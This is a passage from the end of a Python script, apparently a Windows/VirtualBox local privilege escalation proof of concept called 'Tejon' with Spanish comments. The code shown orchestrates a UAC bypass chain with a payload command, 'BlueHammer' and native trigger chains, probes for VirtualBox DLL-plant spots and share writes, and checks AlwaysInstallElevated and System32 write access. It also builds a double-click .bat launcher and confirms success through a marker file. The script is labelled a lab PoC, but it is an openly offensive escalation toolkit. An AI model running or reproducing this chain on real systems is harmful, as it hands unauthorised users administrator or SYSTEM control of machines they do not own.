        hkcu = read_dword(winreg.HKEY_CURRENT_USER, path, "AlwaysInstallElevated")
        vulnerable = (hklm == 1 and hkcu == 1)
        return Resultado(
            "escalada",
            "always_install_elevated",
            vulnerable,
            "VULNERABLE" if vulnerable else "no vulnerable / no policy",
            {"HKLM": hklm, "HKCU": hkcu},
        )

    def opaquepn_cmd_check(self) -> Resultado:
        """Comprueba si se puede escribir en System32 (solo diagnóstico)."""
        probe = Path(sys32("tejon_probe_should_fail.txt"))
        try:
            probe.write_text("x", encoding="utf-8")
            probe.unlink(missing_ok=True)
            return Resultado("escalada", "write_system32", True, "escritura System32 posible (!)")
        except Exception as e:
            return Resultado("escalada", "write_system32", False, f"esperado: {e}")

    def ejecutar(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE ESCALADA / AUDITORÍA")
        return [
            reintentar(self.enable_service_imagepath_check, "unquoted"),
            reintentar(self.always_install_elevated_audit, "aie"),
            reintentar(self.opaquepn_cmd_check, "sys32write"),
        ]


# =============================================================================
# ORQUESTACIÓN / 1-CLICK
# =============================================================================

def guardar_reporte(resultados: List[Resultado], entorno: dict) -> Path:
    rep = {
        "inicio": datetime.now().isoformat(),
        "token": token_info(),
        "admin": is_admin(),
        "system": is_system(),
        "entorno": entorno,
        "resultados": [r.to_dict() for r in resultados],
        "ok": sum(1 for r in resultados if r.exito),
        "total": len(resultados),
    }
    path = LOG_DIR / f"reporte_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    path.write_text(json.dumps(rep, indent=2, ensure_ascii=False), encoding="utf-8")
    logger.info("[+] Reporte: %s", path)
    return path


def crear_launcher_bat() -> Path:
    """Genera run_tejon.bat al lado del script para doble-clic sin consola debug."""
    here = Path(__file__).resolve().parent if "__file__" in dir() else Path.cwd()
    bat = here / "run_tejon.bat"
    py = sys.executable
    script = Path(__file__).resolve() if "__file__" in globals() else here / "tejon_vbox_lpe.py"
    bat.write_text(
        "@echo off\r\n"
        f"\"{py}\" \"{script}\" --fase all\r\n"
        "if errorlevel 1 pause\r\n",
        encoding="utf-8",
    )
    return bat


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(description="Tejon VBox/Windows LPE lab PoC")
    parser.add_argument("--fase", default="all",
                        choices=["all", "uac", "triggers", "bluehammer", "vbox", "escalada"])
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--make-bat", action="store_true", help="Crea run_tejon.bat y sale")
    args = parser.parse_args(argv)

    if args.make_bat:
        p = crear_launcher_bat()
        print(f"Launcher: {p}")
        return 0

    if sys.platform != "win32":
        logger.error("Solo Windows guest")
        return 1

    logger.info("╔" + "═" * 68 + "╗")
    logger.info("║" + " TEJON · Windows/VBox LPE lab PoC ".center(68) + "║")
    logger.info("╚" + "═" * 68 + "╝")
    logger.info("Token: %s", token_info())

    if args.dry_run:
        logger.warning("DRY-RUN: solo enum / sin writes peligrosos")

    entorno = detectar_entorno()
    resultados: List[Resultado] = []

    fases = args.fase
    run_all = fases == "all"

    try:
        if run_all or fases == "uac":
            if not args.dry_run:
                resultados.extend(UACBypass().ejecutar_cadena(PAYLOAD_CMD))
            else:
                resultados.append(Resultado("uac", "dry", True, "skip"))

        if run_all or fases == "triggers":
            if not args.dry_run:
                resultados.extend(TriggersNativos().ejecutar_todos())
            else:
                resultados.append(Resultado("trigger", "dry", True, "skip"))

        if run_all or fases == "bluehammer":
            if not args.dry_run:
                resultados.extend(BlueHammerChain().ejecutar())
            else:
                resultados.append(Resultado("bluehammer", "dry", True, "skip"))

        if run_all or fases == "vbox":
            # enum siempre; writes solo si no dry-run
            vb = VBoxSurface()
            resultados.append(vb.enum())
            if not args.dry_run:
                resultados.extend([
                    reintentar(vb.vbox_control_info, "vb_ctrl"),
                    reintentar(vb.service_privs, "vb_svc"),
                    reintentar(vb.share_write_marker, "vb_share_w"),
                    reintentar(vb.share_path_probe, "vb_share_p"),
                    reintentar(vb.ga_dll_plant_spots, "vb_dll"),
                ])

        if run_all or fases == "escalada":
            resultados.extend(EscaladaLocal().ejecutar())

    except KeyboardInterrupt:
        logger.warning("Interrumpido")
        return 130

    reporte = guardar_reporte(resultados, entorno)

    # Resumen stdout
    print("\n" + "=" * 70)
    print(f"Admin={is_admin()} SYSTEM={is_system()}")
    print(f"OK {sum(1 for r in resultados if r.exito)}/{len(resultados)}")
    print(f"Marker payload esperado: C:\\Users\\Public\\tejon_priv.txt")
    print(f"Reporte: {reporte}")
    print(f"Logs: {LOG_DIR}")
    print("=" * 70)
    for r in resultados:
        flag = "OK" if r.exito else "FAIL"
        print(f"  [{flag}] {r.fase:12} {r.tecnica:28} {r.mensaje[:60]}")

    # éxito lab si al menos una técnica productiva o marker
    marker = Path(r"C:\Users\Public\tejon_priv.txt")
    if marker.is_file():
        logger.info("[+] Marker payload presente — ejecución confirmada")
        return 0
    return 0 if any(r.exito for r in resultados) else 1


if __name__ == "__main__":
    sys.exit(main())
